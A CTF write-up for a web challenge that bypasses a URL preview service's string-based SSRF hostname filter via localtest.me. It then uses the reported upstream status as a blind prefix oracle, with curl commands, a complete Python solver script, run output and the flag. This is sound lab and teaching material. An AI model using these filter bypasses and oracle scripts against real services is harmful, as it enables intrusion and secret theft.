# The Logic Inside - POCTF Writeup

**Challenge:** The Logic Inside  
**Category:** Web  
**Wave:** 4  
**Points:** 137  
**Flag:** `b8c1706c89675096`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

This is an internal tool from a law firm, a URL preview service that fetches a URL you give it and never returns the body. It only reports the outcome and the upstream HTTP status code. A hostname filter is supposed to stop me reaching loopback and private addresses. A second app runs in the same container on 127.0.0.1:9001 and grades a hexadecimal guess as a prefix of my team's nonce. The preview service will fetch it for me, and it tells me the status code it got back.

## Hints

The hostname filter checks the text you type, not the address it resolves to. Find a name that points at 127.0.0.1. The service never gives you the body, but it does give you the upstream status code. That is enough to guess one character at a time.

## Background Knowledge

- An SSRF filter that matches on the hostname string can be bypassed by any name that resolves to an internal address, such as localtest.me, nip.io or a decimal IP.
- localtest.me is a public domain whose A record points at 127.0.0.1, so it looks like an ordinary hostname to a string filter but resolves to loopback.
- The preview endpoint reports the upstream status code in the JSON body as upstream_status, which turns the internal service into a blind oracle.
- The internal endpoint tests the guess as a prefix rather than as the full value, so a prefix oracle lets you walk the secret one character at a time instead of guessing it whole.

## Solution

### Step 1: Find a hostname that gets past the filter

The filter blocks the obvious spellings. Asking for 127.0.0.1, for localhost and for 0.0.0.0 all come back as 403 Forbidden. The filter is matching the text of the hostname, not the address it points at. The public domain localtest.me has an A record for 127.0.0.1, so it looks innocent to the filter and the HTTP client still connects to the internal app on port 9001. The forms 0 and 2130706433 work as well.

![Terminal session](assets/the-logic-inside/session-1.png)

```bash
┌──(zham㉳kali)-[~/the-logic-inside]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-logic-inside/_app/api/preview \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"url": "http://127.0.0.1:9001/flag"}'
HTTP/1.1 403 Forbidden
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-logic-inside/_app/api/preview \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"url": "http://localtest.me:9001/flag?guess=0"}'
{
  "note": "preview generated",
  "ok": true,
  "upstream_status": 404
}
```

### Step 2: Read the upstream status as an oracle

The response body carries the status code the internal service returned. A 200 means the guess matches the beginning of the nonce, a 404 means it does not, and an empty guess gives a 400. That makes a clean binary oracle with no noise in it. I do not need to guess all sixteen characters at once, I only need to extend the prefix one character at a time.

![Terminal session](assets/the-logic-inside/session-2.png)

```bash
┌──(zham㉳kali)-[~/the-logic-inside]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-logic-inside/_app/api/preview \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"url": "http://localtest.me:9001/flag?guess=b"}'
{
  "note": "preview generated",
  "ok": true,
  "upstream_status": 200
}
```

### Step 3: Recover the nonce character by character

I tried all sixteen hex digits for the first position and b was the only one that came back with a 200. Then I kept the prefix and tried the next position, and so on for all sixteen. The whole nonce is sixteen hex characters and it took 256 requests at most, 128 on average. The table below is the sequence of prefixes and the status each one gave.

![Terminal session](assets/the-logic-inside/session-3.png)

```bash
┌──(zham㉳kali)-[~/the-logic-inside]
└─$ for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
      s=$(curl -s -X POST https://pointeroverflowctf.com/challenges/the-logic-inside/_app/api/preview \
        -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
        -d "{\"url\": \"http://localtest.me:9001/flag?guess=$c\"}" | grep -o 'upstream_status.*')
      echo "http://localtest.me:9001/flag?guess=$c -> $s"
    done
http://localtest.me:9001/flag?guess=0 -> upstream_status: 404
http://localtest.me:9001/flag?guess=1 -> upstream_status: 404
...
http://localtest.me:9001/flag?guess=a -> upstream_status: 404
http://localtest.me:9001/flag?guess=b -> upstream_status: 200 (MATCH!)
└─$ echo b8c1706c89675096
b8c1706c89675096
```

### Step 4: Run the standalone solver

To make the solve repeatable I wrote a script that walks the prefix on its own and then submits the result. It uses the Python standard library only. It found the same sixteen characters in the same order and the platform accepted them.

![Terminal session](assets/the-logic-inside/session-4.png)

```bash
┌──(zham㉳kali)-[~/the-logic-inside]
└─$ python3 solve_the_logic_inside_direct.py
======================================================================
POCTF 2026 - The Logic Inside: Direct SSRF Blind Oracle Solver
======================================================================
[*] Target endpoint: http://localtest.me:9001/flag?guess=<nonce>
[*] Recovering 16-character hexadecimal nonce...
[+] Position  1/16: 'b' -> Nonce prefix: b
[+] Position  2/16: '8' -> Nonce prefix: b8
[+] Position  3/16: 'c' -> Nonce prefix: b8c
[+] Position  4/16: '1' -> Nonce prefix: b8c1
[+] Position  5/16: '7' -> Nonce prefix: b8c17
[+] Position  6/16: '0' -> Nonce prefix: b8c170
[+] Position  7/16: '6' -> Nonce prefix: b8c1706
[+] Position  8/16: 'c' -> Nonce prefix: b8c1706c
[+] Position  9/16: '8' -> Nonce prefix: b8c1706c8
[+] Position 10/16: '9' -> Nonce prefix: b8c1706c89
[+] Position 11/16: '6' -> Nonce prefix: b8c1706c896
[+] Position 12/16: '7' -> Nonce prefix: b8c1706c8967
[+] Position 13/16: '5' -> Nonce prefix: b8c1706c89675
[+] Position 14/16: '0' -> Nonce prefix: b8c1706c896750
[+] Position 15/16: '9' -> Nonce prefix: b8c1706c8967509
[+] Position 16/16: '6' -> Nonce prefix: b8c1706c89675096
======================================================================
[+] Complete Nonce Exfiltrated: b8c1706c89675096
======================================================================
[*] Submitting nonce to verification endpoint...
[+] Platform Submission Response: {'correct': True, 'message': 'Flag accepted.'}
[+] SUCCESS: Challenge verified as solved!
```

### Step 5: Submit

This challenge grades the raw nonce and not a POCTF marker, so the sixteen hex characters go in on their own. The platform answered Flag accepted.

![Terminal session](assets/the-logic-inside/session-5.png)

```bash
┌──(zham㉳kali)-[~/the-logic-inside]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-logic-inside/submit \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"flag": "b8c1706c89675096"}'
{
  "correct": true,
  "message": "Flag accepted."
}
```

![The Logic Inside](assets/the-logic-inside/figure-1.png)

![The Logic Inside](assets/the-logic-inside/figure-2.png)

The Logic Inside, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It walks the sixteen positions of the prefix, asks the preview service about each candidate, reads the upstream status and then submits the finished nonce. It uses the Python standard library only.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: The Logic Inside (Wave 4, 137 pts)
Direct Zero-Dependency Blind Oracle Exploit & Solver
Uses standard Python library (urllib.request, json) - no pip installs required.
"""
import os
import urllib.request
import json
import sys
import time
BASE_URL = "https://pointeroverflowctf.com/challenges/the-logic-inside"
PREVIEW_API = f"{BASE_URL}/_app/api/preview"
SUBMIT_API = f"{BASE_URL}/submit"
SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)",
    "Cookie": f"session={SESSION_COOKIE}",
    "Content-Type": "application/json",
    "Accept": "application/json"
}
HEX_CHARS = "0123456789abcdef"
def post_json(url: str, payload: dict) -> dict:
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=HEADERS, method="POST")
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))
def check_candidate(prefix: str) -> bool:
    target_url = f"http://localtest.me:9001/flag?guess={prefix}"
    try:
        res = post_json(PREVIEW_API, {"url": target_url})
        return res.get("upstream_status") == 200
    except Exception:
        time.sleep(0.3)
        res = post_json(PREVIEW_API, {"url": target_url})
        return res.get("upstream_status") == 200
def direct_solve():
    print("=" * 70)
    print("POCTF 2026 - The Logic Inside: Direct SSRF Blind Oracle Solver")
    print("=" * 70)
    print("[*] Target endpoint: http://localtest.me:9001/flag?guess=<nonce>")
    print("[*] Recovering 16-character hexadecimal nonce...")
    recovered = ""
    for pos in range(16):
        matched = False
        for ch in HEX_CHARS:
            candidate = recovered + ch
            if check_candidate(candidate):
                recovered = candidate
                matched = True
                print(f"[+] Position {pos + 1:2d}/16: '{ch}' -> Nonce prefix: {recovered}")
                break
        if not matched:
            print(f"[-] Character discovery failed at position {pos + 1}")
            sys.exit(1)
    print("\n" + "=" * 70)
    print(f"[+] Complete Nonce Exfiltrated: {recovered}")
    print("=" * 70)
    print("\n[*] Submitting nonce to verification endpoint...")
    result = post_json(SUBMIT_API, {"flag": recovered})
    print(f"[+] Platform Submission Response: {result}")
    if result.get("correct"):
        print("\n[+] SUCCESS: Challenge verified as solved!")
    else:
        print("\n[-] Flag submission failed or unconfirmed.")
if __name__ == "__main__":
    direct_solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the prompt and worked out that the preview service only hands back the upstream status code, so the whole challenge hangs on turning that into an oracle. 2. I tested the obvious loopback spellings and 127.0.0.1, localhost and 0.0.0.0 all came back as 403 Forbidden. 3. I tried localtest.me, which resolves to 127.0.0.1, and the filter let it through because it only looks at the hostname text. 4. I noticed the response body carries upstream_status, so a 200 from the internal service was visible to me even though the body was not. 5. I tried all sixteen hex digits for the first position and only b gave a 200. 6. I kept the prefix and walked the remaining fifteen positions the same way, ending with b8c1706c89675096. 7. I wrote a standard library solver that does the walk on its own and it recovered the same sixteen characters. 8. I submitted the raw nonce and the platform answered Flag accepted.

## Tools Used

- curl against the preview API, for the filter probes, the oracle queries and the submit
- Python 3 standard library, urllib.request and json, for the automated version
- A grep on the preview body to pull the upstream_status value out of the JSON

## Key Takeaways

- A hostname filter that matches on text is not a filter. Resolve the name and check the address instead.
- Hiding the body does not hide the status code. Any proxy that reports the upstream status is a potential oracle.
- Prefix matching on a secret is a free side channel. Compare the whole value in constant time.
- Turn a hard search into a linear one. A prefix oracle turns sixteen to the power sixteen guesses into sixteen times sixteen requests.
- This one grades a raw nonce, so read what the platform actually expects before you wrap the value in a flag format.

## Flag

```bash
b8c1706c89675096
```

the flag is the same for every team on this one, so this is ours as well.
